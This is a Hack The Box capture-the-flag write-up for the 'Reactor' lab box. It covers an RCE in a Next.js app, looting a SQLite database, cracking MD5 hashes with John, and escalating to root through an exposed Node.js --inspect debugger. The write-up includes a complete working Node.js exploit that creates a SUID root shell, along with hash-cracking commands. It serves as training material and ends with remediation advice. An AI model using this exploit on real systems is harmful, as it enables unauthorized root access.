# Reactor — HTB Writeup

## Summary

Reactor is a Linux box centered around a Next.js web application ("ReactorWatch").
Initial access comes from a known RCE vulnerability (CVE-2025-66478) in the web app,
which drops us into a restricted shell. From there we loot a SQLite database, crack
an MD5 hash to recover the `engineer` user's SSH password, and finally escalate to
root by abusing a root-owned Node.js process that was started with the `--inspect`
debugger flag left exposed on localhost.

**Attack path:** Web recon → CVE-2025-66478 (RCE) → DB loot → hash cracking → SSH as `engineer` (user flag) → exposed Node inspector → root.

---

## Enumeration

Standard web recon first: fuzzing for hidden directories/files and reviewing the
page source turned up nothing obviously useful — no exposed admin panels, no
interesting comments or client-side secrets.

Pivoting to the application itself, I identified the running stack as a Next.js app
and searched for known vulnerabilities. This led to **CVE-2025-66478**, which yields
remote code execution. A public PoC was available, and running it gave a working
RCE channel into the box.

---

## Foothold — CVE-2025-66478 (RCE)

The PoC produced a pseudo-shell (`RCE>`). It was quirky: it ran each command in a
fresh non-interactive context and appeared to have a WAF/filter that responded with
`[-] Server error (may indicate patched or WAF)` on certain inputs.

Landing directory and initial listing:

```
RCE> pwd
/opt/reactor-app

RCE> ls -la
drwxr-xr-x  5 node node  4096 app
-rw-r--r--  1 node node   276 .env
drwxr-xr-x  7 node node  4096 .next
-rw-r--r--  1 node node   172 next.config.js
drwxr-xr-x 30 node node  4096 node_modules
-rw-r--r--  1 node node   269 package.json
-rw-r--r--  1 node node 29329 package-lock.json
-rw-r-----  1 node node 12288 reactor.db
```

### The .env file

```
RCE> cat .env
# ReactorWatch Configuration
DB_PATH=/opt/reactor-app/reactor.db
DB_TYPE=sqlite3
SENSOR_API_KEY=rw_sk_7f8a9b2c3d4e5f6g7h8i9j0k
ALERT_WEBHOOK=https://alerts.internal.reactor.htb/webhook
NODE_ENV=production
```

Nothing here was directly useful for access, but it confirmed the database type/path
and revealed an internal hostname (`alerts.internal.reactor.htb`) worth noting.

### The database

There was a `reactor.db` SQLite file. I tried to read it with the `sqlite3` CLI, but
every invocation tripped the "Server error" filter — even though `which sqlite3`
confirmed the binary existed at `/usr/bin/sqlite3`. The filter appeared to match on
the command/SQL rather than a missing tool.

The workaround was to skip SQLite entirely. SQLite stores schema and text data as
plaintext inside the file, so `strings` dumps everything without needing any query
engine or triggering the SQL filter:

```
RCE> strings reactor.db
SQLite format 3
CREATE TABLE sensor_logs ( id, timestamp, sensor_id, reading, status )
CREATE TABLE users ( id, username, password_hash, role, email )
engineer 39d97110eafe2a9a68639812cd271e8e operator  engineer@reactor.htb
admin    a203b22191d744a4e70ada5c101b17b8 administrator admin@reactor.htb
...
```

Two accounts with 32-char hex (unsalted MD5) password hashes:

| Username | Hash                             | Role          | Email                |
|----------|----------------------------------|---------------|----------------------|
| admin    | a203b22191d744a4e70ada5c101b17b8 | administrator | admin@reactor.htb    |
| engineer | 39d97110eafe2a9a68639812cd271e8e | operator      | engineer@reactor.htb |

---

## Cracking the hash

The schema has no salt column, so these are straight unsalted MD5 — fast to crack.
I saved both hashes to `hashes.txt`:

```
a203b22191d744a4e70ada5c101b17b8
39d97110eafe2a9a68639812cd271e8e
```

First attempt let John auto-detect the format, and it guessed wrong (loaded them as
`tripcode`/DES and never tried MD5). The fix is to force the raw-MD5 format
explicitly. I also had to use an actual password wordlist rather than a web-content
list:

```
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=raw-md5 hashes.txt
```

This cracked the `engineer` hash, recovering the password. (The `admin` hash did not
crack against rockyou.)

> Tip: `-m 0` in hashcat is the equivalent (`hashcat -m 0 hashes.txt rockyou.txt`),
> and unsalted MD5 often resolves instantly via online lookups like crackstation.net.

---

## User — SSH as engineer

Reusing the cracked password over SSH worked, giving an interactive session as
`engineer`:

```
ssh engineer@reactor
```

The user flag is readable from `engineer`'s home directory.

```
engineer@reactor:~$ cat user.txt
```

---

## Privilege Escalation — Exposed Node.js Inspector

Standard local enumeration (SUID binaries, sudo rights, writable paths, cron) didn't
immediately stand out. The winning check was the process list:

```
engineer@reactor:~$ ps aux | grep node
node   1411  next-server (v15.0.3)
root   1413  /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

A **root-owned** Node.js process running with `--inspect=127.0.0.1:9229`. The V8
inspector protocol has **no authentication** — anyone who can reach the port can
evaluate arbitrary JavaScript inside the process. Since the process runs as root,
that means code execution as root.

Confirming the inspector was live and grabbing the debugger target ID:

```
engineer@reactor:~$ curl -s http://127.0.0.1:9229/json
[ {
  "id": "214e3800-c5f0-4246-80cf-8b5f825ceabb",
  "title": "/opt/uptime-monitor/worker.js",
  "type": "node",
  "webSocketDebuggerUrl": "ws://127.0.0.1:9229/214e3800-c5f0-4246-80cf-8b5f825ceabb"
} ]
```

### Exploitation

The inspector is bound to `127.0.0.1`, so exploitation has to happen on-box, and it
requires a WebSocket client (`curl` can't drive the `Runtime.evaluate` calls). Since
Node is already present, I wrote a small self-contained exploit that:

1. Fetches the debugger target ID from `/json`.
2. Opens a WebSocket to the inspector (implementing just enough of the WS framing
   with built-in modules, so no external deps are needed).
3. Sends a `Runtime.evaluate` call executing a shell command via `child_process`.

The default payload copies `/bin/bash` and sets it SUID root, giving a reusable root
shell:

```javascript
const http=require('http'),crypto=require('crypto');
const CMD=process.argv[2]||'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash && echo done';
const PORT=parseInt(process.argv[3],10)||9229,HOST=process.argv[4]||'127.0.0.1';
function getTarget(){return new Promise((res,rej)=>{http.get({host:HOST,port:PORT,path:'/json'},r=>{let b='';r.on('data',c=>b+=c);r.on('end',()=>{try{const l=JSON.parse(b);if(!l.length)return rej(new Error('no targets'));res(l[0].id)}catch(e){rej(e)}})}).on('error',rej)})}
function evalOn(id,expr){return new Promise((res,rej)=>{const key=crypto.randomBytes(16).toString('base64');const req=http.request({host:HOST,port:PORT,path:'/'+id,headers:{Connection:'Upgrade',Upgrade:'websocket','Sec-WebSocket-Version':'13','Sec-WebSocket-Key':key}});req.on('upgrade',(r,sock)=>{const p=Buffer.from(JSON.stringify({id:1,method:'Runtime.evaluate',params:{expression:expr,includeCommandLineAPI:true,returnByValue:true}}));const m=crypto.randomBytes(4);const len=p.length;let h;if(len<126)h=Buffer.from([0x81,0x80|len]);else h=Buffer.from([0x81,0x80|126,(len>>8)&0xff,len&0xff]);const mk=Buffer.alloc(len);for(let i=0;i<len;i++)mk[i]=p[i]^m[i%4];sock.write(Buffer.concat([h,m,mk]));let buf=Buffer.alloc(0);sock.on('data',c=>{buf=Buffer.concat([buf,c]);while(buf.length>=2){let pl=buf[1]&0x7f,off=2;if(pl===126){if(buf.length<4)return;pl=buf.readUInt16BE(2);off=4}else if(pl===127){if(buf.length<10)return;pl=Number(buf.readBigUInt64BE(2));off=10}if(buf.length<off+pl)return;const f=buf.slice(off,off+pl);buf=buf.slice(off+pl);try{const msg=JSON.parse(f.toString());if(msg.id===1){sock.end();return res(msg.result)}}catch(_){}}});sock.on('error',rej)});req.on('error',rej);req.end()})}
(async()=>{try{const id=await getTarget();console.log('[+] target',id);const expr="require('child_process').execSync("+JSON.stringify(CMD)+",{encoding:'utf8'})";const r=await evalOn(id,expr);if(r&&r.result&&r.result.value!==undefined)console.log('[+] output:\n'+r.result.value);else console.log('[+] result:\n'+JSON.stringify(r));}catch(e){console.error('[-]',e.message);process.exit(1)}})();
```

Drop it to disk with a heredoc (quoted `'EOF'` prevents shell expansion of the
script contents):

```bash
cat > /tmp/exploit.js <<'EOF'
... (script above) ...
EOF
```

Run it and drop into a root shell:

```
engineer@reactor:~$ node /tmp/exploit.js
[+] target 214e3800-c5f0-4246-80cf-8b5f825ceabb
[+] output:
done

engineer@reactor:~$ /tmp/rootbash -p
rootbash-5.1# id
uid=1001(engineer) gid=1001(engineer) euid=0(root) groups=...
```

The script can also run arbitrary commands directly:

```
node /tmp/exploit.js "id"
node /tmp/exploit.js "cat /root/root.txt"
```

### Alternative: SSH tunnel + Chrome DevTools

Since the inspector is on localhost, you can also forward it and drive it from a real
DevTools UI:

```
ssh -L 9229:127.0.0.1:9229 engineer@reactor
# then open chrome://inspect, add 127.0.0.1:9229, "inspect", and in the console:
require('child_process').execSync('id').toString()
```

Root flag:

```
rootbash-5.1# cat /root/root.txt
```

---

## Key Takeaways

- **`strings` beats a blocked `sqlite3`.** SQLite files hold schema and text data in
  plaintext, so you can loot them even when the CLI is filtered or unavailable.
- **Force the hash format.** John's auto-detection picked DES/tripcode over MD5;
  `--format=raw-md5` plus a real password wordlist (rockyou) was needed.
- **Never expose the Node `--inspect` debugger.** The V8 inspector protocol is
  unauthenticated; a root process with `--inspect` is a direct, reliable root RCE for
  anyone who can reach the port.

## Remediation Notes

- Patch/upgrade the Next.js app to remediate CVE-2025-66478.
- Store password hashes with a slow, salted algorithm (bcrypt/argon2), not MD5.
- Never run production services with `--inspect`; if debugging is required, bind it
  to a Unix socket or firewall it and remove it from production configs.
